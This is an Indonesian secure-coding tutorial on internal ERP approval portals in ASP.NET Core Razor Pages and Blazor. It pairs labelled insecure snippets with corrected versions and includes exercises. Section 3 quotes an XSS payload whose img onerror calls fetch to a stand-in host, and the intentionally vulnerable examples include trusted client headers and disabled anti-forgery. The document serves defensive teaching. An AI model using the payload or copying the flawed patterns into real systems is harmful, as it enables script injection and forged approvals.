
### 1. Mempercayai identitas dari header HTTP atau hidden form field

```csharp
// Pseudo-code, tidak untuk dijalankan (salah)
app.MapPost("/ui/pr-approvals/{id}/approve", async (string id, HttpRequest req, IPrService svc) =>
{
    var form = await req.ReadFormAsync();
    var approverOid = form["approverOid"].ToString();
    var role = req.Headers["X-Entra-Role"].ToString();
    if (role != "Approver") return Results.Forbid();
    await svc.ApproveAsync(id, approverOid);
    return Results.Ok();
});
```

Akibatnya: penyerang internal (atau staf biasa) cukup mengubah nilai `approverOid` di DevTools menjadi `oid` milik direktur dan menambahkan header `X-Entra-Role: Approver` untuk menyetujui PR bernilai besar atas nama orang lain. Catatan audit trail pun menjadi palsu sepenuhnya.

```csharp
// Ilustrasi production (benar)
app.MapPost("/ui/pr-approvals/{id}/approve",
    async (string id, ClaimsPrincipal user, IPrApprovalWorkflow workflow, CancellationToken ct) =>
    {
        var approverOid = user.FindFirst("http://schemas.microsoft.com/identity/claims/objectidentifier")?.Value;
        if (string.IsNullOrWhiteSpace(approverOid))
        {
            return Results.Forbid();
        }

        var outcome = await workflow.ApproveAsync(id, approverOid, ct);
        return outcome switch
        {
            ApprovalOutcome.Approved => Results.Redirect("/ui/pr-approvals"),
            ApprovalOutcome.NotFound => Results.NotFound(),
            ApprovalOutcome.SelfApprovalForbidden => Results.Forbid(),
            _ => Results.Conflict()
        };
    })
    .RequireAuthorization("CanApprovePurchaseRequest");
```

### 2. Mematikan atau melewatkan validasi anti-forgery token pada POST

```html
<!-- Ilustrasi (salah): mematikan proteksi CSRF di Razor Pages -->
<form method="post" asp-antiforgery="false" action="/ui/pr-approvals/PR-01/approve">
    <button type="submit">Setujui PR</button>
</form>
```

Akibatnya: setiap situs web eksternal dapat menyisipkan form tersembunyi yang otomatis mengirim `POST` ke portal internal saat seorang approver sedang login. Browser tetap menyertakan authentication cookie, sehingga PR palsu dapat disetujui tanpa sepengetahuan pengguna ([CSRF](../../../05-lampiran/glosarium.md#csrf)).

```razor
@* Ilustrasi production (benar): aktifkan anti-forgery di Blazor Static SSR / Razor Pages *@
<form method="post" @formname="approve-pr" @onsubmit="ApproveAsync">
    <AntiforgeryToken />
    <button type="submit">Setujui PR</button>
</form>
```

> [!WARNING]
> **Jebakan:** Membuka endpoint POST approval HTML tanpa memvalidasi anti-forgery token — atau menambahkan `[IgnoreAntiforgeryToken]` demi "cepat menyelesaikan error 400 saat uji coba" — memungkinkan situs luar memicu persetujuan PR secara diam-diam saat approver sedang login ke portal internal. Jika memakai AJAX/`fetch`, jangan matikan token; kirim token tersebut lewat header `RequestVerificationToken`.

### 3. Menyusun HTML mentah tanpa encoding atau memakai `@Html.Raw` pada data pengguna

```csharp
// Pseudo-code, tidak untuk dijalankan (salah)
public string RenderPrList(IEnumerable<(string Id, string Note)> prs)
{
    var rows = string.Join("", prs.Select(p => $"<li>{p.Id} — {p.Note}</li>"));
    return $"<ul>{rows}</ul>";
}
```

Akibatnya: jika catatan PR mengandung payload seperti `<img src=x onerror="fetch('https://evil.test?p=1')">`, skrip tersebut dieksekusi di browser setiap approver yang membuka halaman antrean ([XSS](../../../05-lampiran/glosarium.md#xss)). Penyerang bahkan dapat memakai skrip itu untuk membaca anti-forgery token di DOM lalu memicu approval otomatis secara diam-diam atas nama korban.

```csharp
// File: kode/src/Belajar.InternalUi/Program.cs (kutipan method RenderHtml yang benar)
    public string RenderHtml()
    {
        var items = string.Join("", _prs.Select(kv =>
            $"<li>{WebUtility.HtmlEncode(kv.Key)} - {WebUtility.HtmlEncode(kv.Value.Title)} ({WebUtility.HtmlEncode(kv.Value.Status)})</li>"));
        return $"<!doctype html><html><body><h1>Approval PR Internal</h1><ul>{items}</ul></body></html>";
    }
```

Pada file `.cshtml` atau `.razor`, biarkan sintaks Razor standar (`@pr.Note`) yang bekerja dan hindari `@Html.Raw` atau `(MarkupString)` kecuali input sudah melewati HTML sanitizer berbasis allowlist yang ketat.

### 4. Memasang `@rendermode InteractiveServer` secara global untuk portal CRUD

```razor
@* Ilustrasi (salah): seluruh portal memakai circuit WebSocket meski isinya form statis *@
<Routes @rendermode="InteractiveServer" />
```

Akibatnya: setiap pengguna internal yang membuka portal dan meninggalkannya di tab latar belakang mengikat satu circuit SignalR beserta state komponen di RAM server. Saat puluhan atau ratusan staf pabrik dan kantor pusat membuka portal bersamaan, memori membengkak, rolling deployment memutus seluruh form yang sedang diisi pengguna, dan load balancer memaksa sticky session yang menyulitkan autoscaling.

```razor
@* Ilustrasi production (benar): biarkan Routes Static SSR dan isolasi interaktivitas *@
<Routes />

@* Hanya widget monitor real-time yang diberi mode interaktif *@
<MrpProgressMonitor @rendermode="InteractiveServer" JobId="@_activeJobId" />
```

### 5. Mengotorisasi hanya di halaman `GET` atau membandingkan token secara naif

```csharp
// File: kode/src/Belajar.InternalUi/Program.cs (kutipan yang perlu diperkeras di production)
app.MapPost("/ui/pr-approvals/{id}/approve", (string id, HttpRequest http, InternalPrApprovalUiService svc) =>
{
    var oid = http.Headers["X-Entra-Oid"].ToString();
    var token = http.Headers["X-AntiForgery-Token"].ToString();
    if (string.IsNullOrWhiteSpace(oid)) return Results.Unauthorized();
    if (token != "valid-antiforgery-token") return Results.BadRequest(new { error = "Anti-forgery token tidak valid" });
    return svc.ApprovePr(id, oid) ? Results.Ok(new { id, status = "Approved" }) : Results.NotFound();
});
```

Akibatnya: menyembunyikan tombol **Setujui PR** pada respons `GET` untuk pengguna non-approver tidak melindungi endpoint `POST`. Setiap pengguna terautentikasi (misalnya `PurchasingStaff` yang baru membuat PR) dapat menembak langsung `POST /ui/pr-approvals/PR-01/approve` dan berhasil menyetujui dokumennya sendiri (melanggar BR-07 dan [IDOR](../../../05-lampiran/glosarium.md#idor)/broken function-level authorization). Di samping itu, perbandingan string `!=` pada validator token kustom tidak constant-time.

```csharp
// Ilustrasi perbaikan berbasis pola solusi/latihan-2 dan latihan-4
static bool CanApprove(string? oid, string? role, string creatorOid, string providedToken, string expectedToken)
{
    var hasRole = !string.IsNullOrWhiteSpace(oid) && role == "Approver";
    var notSelfApproval = !string.Equals(oid, creatorOid, StringComparison.Ordinal);
    var providedBytes = System.Text.Encoding.UTF8.GetBytes(providedToken);
    var expectedBytes = System.Text.Encoding.UTF8.GetBytes(expectedToken);
    var validToken = providedBytes.Length == expectedBytes.Length
        && System.Security.Cryptography.CryptographicOperations.FixedTimeEquals(providedBytes, expectedBytes);
    return hasRole && notSelfApproval && validToken;
}
```

## Di dunia nyata

Di lingkungan ERP manufaktur seperti **PT Jati Rekaan Furnitama** (pabrik dan gudang bahan baku di Jepara, gudang distribusi di Surabaya, serta anak perusahaan opsional **CV Rotan Rekaan** di Cirebon), portal approval internal berbasis Razor Pages atau Blazor Static SSR sering menjadi "jembatan pragmatis" yang memangkas banyak pekerjaan lintas tim:

- **Antrean approval PR dan delegasi cuti:** Manajer pembelian hanya membuka halaman ini beberapa kali sehari untuk menyetujui PR papan jati, MDF, atau hardware finishing. Dengan SSO Microsoft Entra ID, mereka tidak perlu mengingat password baru, dan staf IT cukup menonaktifkan akun di satu tempat ketika karyawan resign. Setiap klik **Setujui PR** memicu validasi BR-07 dan mencatat `oid` immutable ke audit trail agar auditor eksternal dapat menelusuri rantai persetujuan dengan yakin.
- **Layar operasional gudang dan laporan cetak:** Di gudang Surabaya maupun Jepara, formulir konfirmasi penerimaan barang dan laporan HTML ringkasan stock opname jauh lebih tahan banting bila dirender sebagai HTML statis melalui Razor Pages. Jika koneksi Wi-Fi gudang sempat tersendat di antara rak kayu, tidak ada circuit SignalR yang tiba-tiba menampilkan layar *"Attempting to reconnect to the server"* dan memblokir pengguna membaca data.
- **Penempatan SPA atau interaktivitas yang tepat sasaran:** Ketika nanti tim PPIC meminta editor visual penjadwalan produksi mingguan (Gantt chart interaktif drag-and-drop) atau layar pemantauan status MRP run yang berubah setiap detik, barulah tim menempatkan satu island `InteractiveServer` atau SPA kecil yang memanggil REST API ERP. Dengan cara ini, kompleksitas hanya dibayar di tempat yang benar-benar memberi nilai operasional.

## Latihan

Kerjakan 4 latihan berjenjang berikut tanpa melihat folder `solusi/` terlebih dahulu. Setiap solusi berupa single-file C# (.NET 10 file-based app) yang dapat dijalankan langsung dengan `dotnet run <NamaFile>.cs`.

1. **[Dasar] SSR vs SPA Decision Advisor** — Buat fungsi rekomendasi arsitektur UI yang mengembalikan `BLAZOR_SSR` untuk skenario back-office seperti `"internal-pr-approval"` dan `"master-data-crud"`, serta mengembalikan `SPA` untuk skenario interaktif berat seperti `"realtime-gantt-editor"`. Bandingkan dengan [solusi/latihan-1](solusi/latihan-1/README.md).
   - *Kriteria selesai:* `dotnet run .\solusi\latihan-1\SsrVsSpaDecisionAdvisor.cs` mencetak `LULUS SsrVsSpaDecisionAdvisor` tanpa exception.
2. **[Menengah] Anti-Forgery Token Validator** — Implementasikan fungsi `IsValidToken(string provided, string expected)` menggunakan `UTF8.GetBytes` dan `CryptographicOperations.FixedTimeEquals` untuk mencegah timing side-channel, sekaligus memastikan panjang byte yang berbeda langsung mengembalikan `false`. Bandingkan dengan [solusi/latihan-2](solusi/latihan-2/README.md).
   - *Kriteria selesai:* `dotnet run .\solusi\latihan-2\AntiForgeryTokenValidator.cs` menolak token yang salah maupun berbeda panjang dan mencetak `LULUS AntiForgeryTokenValidator`.
3. **[Menengah] PR Approval HTML Renderer** — Tulis fungsi rendering item daftar PR ke elemen `<li>...</li>` yang selalu meng-encode ID maupun judul PR memakai `WebUtility.HtmlEncode` sehingga payload `<script>alert(1)</script>` tidak pernah muncul sebagai tag mentah di HTML keluaran. Bandingkan dengan [solusi/latihan-3](solusi/latihan-3/README.md).
   - *Kriteria selesai:* `dotnet run .\solusi\latihan-3\PrApprovalHtmlRenderer.cs` memastikan hasil tidak memuat `<script>` dan mencetak `LULUS PrApprovalHtmlRenderer`.
4. **[Tantangan] Entra ID OIDC Claim Guard** — Implementasikan guard otorisasi `IsAuthorizedApprover(string? oid, string? role)` yang mewajibkan klaim `oid` non-whitespace dan role tepat `"Approver"` (fail-closed terhadap nilai `null`, string kosong, atau role lain). Bandingkan dengan [solusi/latihan-4](solusi/latihan-4/README.md).
   - *Kriteria selesai:* `dotnet run .\solusi\latihan-4\EntraIdOidcClaimGuard.cs` menolak kombinasi `oid` kosong/`null` dan mencetak `LULUS EntraIdOidcClaimGuard`.

## Ringkasan

- Pilih Razor Pages atau Blazor Static SSR untuk portal back-office ERP (approval PR, CRUD master data, laporan cetak) agar tidak menanggung biaya duplikasi DTO, pipeline SPA, dan manajemen token di browser.
- Gunakan Blazor Static SSR sebagai mode default karena stateless dan hemat memori; terapkan `@rendermode InteractiveServer` secara selektif hanya pada komponen kecil yang benar-benar butuh state real-time, dengan kesadaran atas kebutuhan sticky session atau Azure SignalR Service.
- Pada form Blazor Static SSR, selalu berikan `@formname` unik, pakai `[SupplyParameterFromForm]` tanpa inline initializer (hindari `BL0008`), dan sertakan `<AntiforgeryToken />` di dalam `<form method="post">`.
- Amankan portal internal memakai Microsoft Entra ID ([OIDC](../../../05-lampiran/glosarium.md#oidc) Authorization Code Flow + PKCE) melalui `Microsoft.Identity.Web`, dan gunakan klaim `oid` yang immutable (bukan `email`) untuk audit trail serta aturan pemisahan tugas BR-07.
- Anti-forgery token melindungi endpoint perubahan state dari [CSRF](../../../05-lampiran/glosarium.md#csrf), sedangkan HTML encoding otomatis (`@Model.Notes` atau `WebUtility.HtmlEncode`) melindungi pengguna dari [XSS](../../../05-lampiran/glosarium.md#xss); perbandingan token manual harus memakai `CryptographicOperations.FixedTimeEquals`.
- Project di `kode/ErpInternalUi.slnx` adalah simulasi offline berbasis header untuk pengujian deterministik; di production jangan pernah mempercayai header identitas dari client dan selalu otorisasi ulang role beserta BR-07 pada setiap handler `POST`, bukan hanya di halaman `GET`.
- Sebelum men-scale lebih dari satu replika pod, persistensikan ASP.NET Core Data Protection key ring di storage bersama dan konfigurasikan Forwarded Headers untuk reverse proxy TLS.

## Referensi resmi

- [ASP.NET Core Blazor render modes (.NET 10)](https://learn.microsoft.com/en-us/aspnet/core/blazor/components/render-modes?view=aspnetcore-10.0)
- [ASP.NET Core Blazor forms overview (.NET 10)](https://learn.microsoft.com/en-us/aspnet/core/blazor/forms/?view=aspnetcore-10.0)
- [ASP.NET Core Blazor routing and navigation (.NET 10)](https://learn.microsoft.com/en-us/aspnet/core/blazor/fundamentals/routing?view=aspnetcore-10.0)
- [ASP.NET Core Blazor Server security (.NET 10)](https://learn.microsoft.com/en-us/aspnet/core/blazor/security/server/?view=aspnetcore-10.0)
- [Host and deploy ASP.NET Core server-side Blazor apps (.NET 10)](https://learn.microsoft.com/en-us/aspnet/core/blazor/host-and-deploy/server/?view=aspnetcore-10.0)
- [Introduction to Razor Pages in ASP.NET Core (.NET 10)](https://learn.microsoft.com/en-us/aspnet/core/razor-pages/?view=aspnetcore-10.0)
- [Prevent Cross-Site Request Forgery (XSRF/CSRF) attacks in ASP.NET Core (.NET 10)](https://learn.microsoft.com/en-us/aspnet/core/security/anti-request-forgery?view=aspnetcore-10.0)
- [Prevent Cross-Site Scripting (XSS) in ASP.NET Core (.NET 10)](https://learn.microsoft.com/en-us/aspnet/core/security/cross-site-scripting?view=aspnetcore-10.0)
- [Configure ASP.NET Core Data Protection (.NET 10)](https://learn.microsoft.com/en-us/aspnet/core/security/data-protection/configuration/overview?view=aspnetcore-10.0)
- [Quickstart: Add sign-in with Microsoft to an ASP.NET Core web app](https://learn.microsoft.com/en-us/entra/identity-platform/quickstart-web-app-aspnet-core-sign-in)
- [Microsoft identity platform ID token claims reference](https://learn.microsoft.com/en-us/entra/identity-platform/id-token-claims-reference)
- [CryptographicOperations.FixedTimeEquals Method (.NET 10)](https://learn.microsoft.com/en-us/dotnet/api/system.security.cryptography.cryptographicoperations.fixedtimeequals?view=net-10.0)
- [OWASP Cross-Site Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
- [OWASP Cross-Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)

## Checkpoint capstone

Terapkan modul ini secara opsional ke [Capstone Mini ERP Manufaktur — Milestone M5](../../capstone-erp-manufaktur/README.md) untuk memenuhi Acceptance Criteria `M5-F10`:

- [ ] Halaman daftar dan form approval PR server-rendered (Razor Pages atau Blazor Static SSR) berjalan tanpa memerlukan koneksi WebSocket SignalR global.
- [ ] Akses ke halaman `GET` maupun handler `POST` approval PR dilindungi autentikasi Microsoft Entra ID (`AddMicrosoftIdentityWebApp`) dan policy role `Approver` berbasis `ClaimsPrincipal`.
- [ ] Setiap form `POST` approval PR memvalidasi anti-forgery token (`__RequestVerificationToken` / `<AntiforgeryToken />`) dan menolak request tanpa token valid dengan `400 Bad Request`.
- [ ] Seluruh judul PR, nama pemohon, dan catatan approval dirender ter-encode secara otomatis (HTML encoding) untuk mencegah [XSS](../../../05-lampiran/glosarium.md#xss).
- [ ] Handler `POST` menegakkan aturan pemisahan tugas BR-07 (pembuat PR tidak boleh menyetujui PR miliknya sendiri, ditolak `403 Forbidden`) serta mencatat klaim `oid` immutable pada audit trail ERP.
- [ ] Integration test dengan `WebApplicationFactory<Program>` menguji akses tanpa login (`401`), role tidak sesuai (`403`), anti-forgery hilang (`400`), HTML encoding payload XSS, dan approval valid (redirect PRG / `200`).

---

← [52 · Workflow & approval engine](../52-workflow-dan-approval-engine/README.md) · [Bagian VII](../README.md) · [Silabus](../../../SILABUS.md) · [Capstone Mini ERP Manufaktur](../../capstone-erp-manufaktur/README.md) →
